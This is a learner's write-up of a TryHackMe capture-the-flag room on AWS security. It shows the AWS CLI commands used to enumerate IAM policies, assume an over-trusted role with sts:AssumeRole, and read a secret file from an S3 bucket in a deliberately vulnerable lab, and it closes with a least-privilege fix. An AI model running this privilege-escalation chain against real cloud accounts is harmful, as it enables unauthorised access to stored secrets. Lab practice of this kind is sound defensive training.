# 🎄 Cloud/DevOps Day 24: Unguided Challenge — TryHackMe "AWS Security - S3cret Santa"

<p align="center">
  <img src="https://img.shields.io/badge/cloud--devops-day_24-blue?style=for-the-badge" alt="Day 24"/>
  <img src="https://img.shields.io/badge/platform-TryHackMe_(Advent_of_Cyber_2025)-orange?style=for-the-badge" alt="Platform"/>
  <img src="https://img.shields.io/badge/room_progress-100%25-success?style=for-the-badge" alt="100% Complete"/>
</p>

> Day 23 ended with a real detection bug hidden rather than fixed. Day 24 is the opposite kind of day: a real TryHackMe room, worked start to finish, completing a genuine AWS privilege-escalation chain — the same IAM/role/S3 concepts built hands-on across this entire phase, now applied against someone else's deliberately-vulnerable account.

---

## 🏆 Day 23 Recap — What the Combined Security Audit Taught Me

- Skipping a role from evaluation isn't the same as fixing why it was being mis-evaluated — `cluster-admin`'s false-negative was hidden, not resolved.
- Graceful environment-down handling was genuinely proven working in both directions.

---

## 🎯 Mission Briefing

**Option chosen: Option A** — a real TryHackMe room, **"AWS Security - S3cret Santa"** (TryHachMe's Advent of Cyber 2025, Day 23 room), worked with my own judgement, no lab sheet. The room's own stated goal: "Learn the basics of AWS enumeration." It's structured as a themed scenario — "Sir Carrotbane," a compromised-looking AWS identity, needs to be enumerated and escalated to recover a hidden secret.

```
🎄 MISSION: Work a Real TryHackMe AWS Room, Start to Finish
──────────────────────────────────────────
[x] Room started (0% progress)
[x] Initial lab-provisioning delay handled correctly (retried after "Setting up the cloud lab...")
[x] Starting identity confirmed: sir.carrotbane, with one inline policy
[x] Enumerated that policy's actual permissions - found sts:AssumeRole granted
[x] Found and assumed the "bucketmaster" role sir.carrotbane was trusted to assume
[x] Used the assumed role's access to find and read a real S3 bucket's secret file
[x] FLAG CAPTURED: THM{moe_like_sir_cloudbane}
──────────────────────────────────────────
STATUS: Cloud/DevOps Day 24 — Room completed 100%, full privilege-escalation chain confirmed
```

---

## 💻 What I Actually Did

*(Platform: TryHackMe, target IP `10.49.133.155`)*

### 🏗️ Started the room
The room's landing page confirmed 0% progress at the start — "AWS Security - S3cret Santa," ~30 minutes estimated, learning AWS enumeration basics.

![Room at the very start, 0% progress](Screenshots/01-room-overview.png)

### 🔍 Task 2 — IAM theory, and a real lab-provisioning delay
```
$ aws iam list-users
Setting up the cloud lab. Please try running this command again in 30 seconds...
$ aws iam list-user-policies --user-name sir.carrotbane
Setting up the cloud lab. Please try running this command again in 30 seconds...
... (repeated a few times, including two get-caller-identity attempts)
```
The lab environment needed real time to provision — several early commands failed with the same "setting up" message before anything was ready. Waiting and retrying (rather than assuming something was wrong) resolved it:
```
$ aws iam list-users
"Users": [{"UserName": "sir.carrotbane", ...}]
$ aws iam list-user-policies --user-name sir.carrotbane
"PolicyNames": ["SirCarrotbanePolicy"]
```

![Early commands failing, then succeeding once the lab finished provisioning](Screenshots/02-aws-identity.png)

### 🔍 Task 3 — Enumerating the actual permissions
```
$ aws sts get-caller-identity
"Arn": "arn:aws:iam::123456789012:user/sir.carrotbane"

$ aws iam get-user-policy --user-name sir.carrotbane --policy-name SirCarrotbanePolicy
"Action": [
  "iam:ListUsers", "iam:ListGroups", "iam:ListRoles",
  "iam:ListAttachedUserPolicies", "iam:ListAttachedGroupPolicies", "iam:ListAttachedRolePolicies",
  "iam:GetUserPolicy", "iam:GetGroupPolicy", "iam:GetRolePolicy",
  "iam:GetUser", "iam:GetGroup", "iam:ListGroupsForUser",
  "iam:ListUserPolicies", "iam:ListGroupPolicies", "iam:ListRolePolicies",
  "sts:AssumeRole"
], ...
```
**The key discovery**: alongside a long list of read-only IAM enumeration permissions, `sir.carrotbane`'s own inline policy grants **`sts:AssumeRole`** — the actual privilege-escalation path, hiding in plain sight inside what otherwise looks like a harmless read-only policy.

![sir.carrotbane's real inline policy, including sts:AssumeRole](Screenshots/03-iam-enumeration.png)

### 🔍 Task 4 — Finding and assuming a more privileged role
```
$ aws iam list-roles
"RoleName": "bucketmaster"
"AssumeRolePolicyDocument": { "Principal": { "AWS": "arn:aws:iam::123456789012:user/sir.carrotbane" } }
```
The `bucketmaster` role's own trust policy explicitly names `sir.carrotbane` as allowed to assume it — exactly the role/permission combination that makes this exploitable.
```
$ aws sts assume-role --role-arn arn:aws:iam::123456789012:role/bucketmaster --role-session-name TBFC
"Credentials": { "AccessKeyId": "ASIARPUZDIKFZTM7ELV", ... }

$ export AWS_ACCESS_KEY_ID=...
$ export AWS_SECRET_ACCESS_KEY=...
$ export AWS_SESSION_TOKEN=...

$ aws sts get-caller-identity
"Arn": "arn:aws:sts::123456789012:assumed-role/bucketmaster/TBFC"
```
**Role assumption genuinely confirmed** — `get-caller-identity` before and after shows the identity actually changed, from `user/sir.carrotbane` to `assumed-role/bucketmaster/TBFC`, with real temporary credentials now active in the shell.

![Role enumerated, assumed, and the new identity confirmed](Screenshots/04-role-assumption.png)

### 🔍 Task 5 — Using the new access to find and read the secret
```
$ aws s3api list-objects --bucket easter-secrets-123145
"Contents": [
  {"Key": "cloud_password.txt", "Size": 29, ...},
  {"Key": "groceries.txt", "Size": 28, ...}
]

$ aws s3api get-object --bucket easter-secrets-123145 --key cloud_password.txt cloud_password.txt
$ cat cloud_password.txt
THM{moe_like_sir_cloudbane}
```
**Flag captured**, using the `bucketmaster` role's own access — the `sir.carrotbane` identity alone could never have reached this bucket.

![The flag, retrieved via the assumed role's S3 access](Screenshots/05-s3-investigation.png)

### 🏁 Room completed
```
Room completed: 100%
```
![Room marked 100% complete](Screenshots/06-room-completed.png)

---

## 🧪 What I Actually Found

- [x] **The single most confident finding**: `sir.carrotbane`'s inline policy grants `sts:AssumeRole`, and the `bucketmaster` role's trust policy explicitly allows `sir.carrotbane` to assume it — a complete, confirmed privilege-escalation path, not an assumption
- [x] Role assumption verified independently both ways: `get-caller-identity` before (`user/sir.carrotbane`) and after (`assumed-role/bucketmaster/TBFC`)
- [x] The final flag retrieved from a real S3 object, using the escalated role's access specifically
- [x] A genuine lab-infrastructure delay (cloud environment still provisioning) correctly handled by waiting and retrying, not treated as a tool or command failure
- [ ] **Nothing was left unfinished** — the room reached 100% completion, a clean result for this particular day

---

## 🎯 Mini Challenges

> **🥊 Challenge 1: Why Was `sts:AssumeRole` Hiding Inside an Apparently Read-Only Policy So Effective?**
> Every other permission in `SirCarrotbanePolicy` is a harmless `List`/`Get` action. Why does one extra permission change everything?

<details>
<summary>My answer</summary>

Because `sts:AssumeRole` isn't a read-only action at all — it's the one permission that lets an identity become someone else, temporarily. A policy reviewer skimming a long list of `iam:List*`/`iam:Get*` actions could easily miss the one line that actually matters, especially since it's alphabetically and structurally identical-looking to the rest. This is exactly the same "one dangerous line buried among many safe ones" pattern from Day 03/12/13's IAM audits — just encountered from the attacker's side this time instead of the auditor's.

</details>

> **🥊 Challenge 2: Why Confirm the Role Assumption via `get-caller-identity` Rather Than Trusting `assume-role`'s Own Success Message?**
> `aws sts assume-role` already returned real credentials without erroring. Wasn't that proof enough?

<details>
<summary>My answer</summary>

The same "verify independently" discipline from Day 05/08/14 applies directly here: `assume-role` succeeding only proves the API call was accepted, not that the exported credentials are actually active in the current shell session. Running `get-caller-identity` with the new environment variables set is the real confirmation that the identity genuinely changed — and it did, cleanly, from `user/sir.carrotbane` to `assumed-role/bucketmaster/TBFC`.

</details>

> **🥊 Challenge 3: Why Did Waiting Out the "Setting Up the Cloud Lab" Messages Matter, Rather Than Assuming Something Was Broken?**
> Several early commands failed identically. Why not troubleshoot the AWS CLI configuration instead?

<details>
<summary>My answer</summary>

Because the error message itself was explicit and specific — it wasn't a generic AWS CLI error (credentials, permissions, connectivity), it was the room's own infrastructure stating plainly that it needed more time. Reading the actual error message rather than assuming a category of problem (and retrying exactly what it suggested) resolved it correctly, with zero wasted troubleshooting on the wrong layer.

</details>

> **🥊 Challenge 4: How Does This Whole Chain Map Onto Everything Learned Across This Phase?**
> This is a real external validation of 23 days of hands-on work. Where does each piece connect?

<details>
<summary>My answer</summary>

Directly: enumerating a user's own inline policy (Day 03's exact `iam get-policy`-style commands), recognizing an overly-broad permission buried in a policy (Days 03/12/13's wildcard-detection lesson, here manually rather than via script), finding and reading a role's trust policy to see who's allowed to assume it (Day 12's exact concept), and finally using S3 `list-objects`/`get-object` to retrieve a file from a bucket (Day 01/05's exact commands). This room is essentially a guided demonstration that the individual pieces practiced all phase genuinely compose into a real attack chain.

</details>

---

## 🧩 Quick Brain Check

1. Why is `sts:AssumeRole` a fundamentally different kind of permission than the `List`/`Get` actions around it?
2. What does confirming an identity change via `get-caller-identity` prove that a successful `assume-role` call alone doesn't?
3. Why does reading an error message's exact wording matter before deciding what to troubleshoot?
4. Which specific Days' concepts does each step of this chain (policy enumeration, role trust, S3 access) map back to?
5. What would a defender need to change to prevent this exact chain (hint: think about both the user's policy and the role's trust policy)?

---

## 🐛 Errors / Gotchas I Hit

- **Several early commands failed with "Setting up the cloud lab... try again in 30 seconds"** — a genuine infrastructure delay, not a configuration mistake; resolved by waiting and retrying exactly as the message suggested.
- No other errors — the enumeration → role discovery → assumption → S3 access chain worked cleanly on each attempt.

---

## 🔐 Security Relevance

This room is a clean, real demonstration of IAM privilege escalation via over-permissioned trust policies — one of the most common real-world AWS misconfiguration classes, and the exact category `cloudaudit.sh`'s Check 3 (Day 12) was built to catch. The fix here would be straightforward: remove `sts:AssumeRole` from `SirCarrotbanePolicy` unless `sir.carrotbane` genuinely needs to assume `bucketmaster`, and if it IS needed, scope the trust policy and the assumed role's own permissions as narrowly as the actual use case requires — least privilege, applied at both ends of the trust relationship.

---

## 🧠 Today's Takeaway

A clean, fully completed real-world validation of this entire phase's IAM and S3 concepts: enumerate a policy carefully enough to spot the one permission that matters, follow a role's trust relationship to where it actually leads, confirm the escalation genuinely happened rather than assuming it, and use the new access to reach the real goal. Unlike several recent days (Day 20's recurring crash-loop, Day 22/23's hidden detection bug), today ended with every piece working and confirmed — a good note to carry into tomorrow's phase retrospective.

---

⬅️ [Back to Cloud/DevOps index](../README.md) | ➡️ Next up: **Cloud/DevOps Day 25 (phase retrospective)**
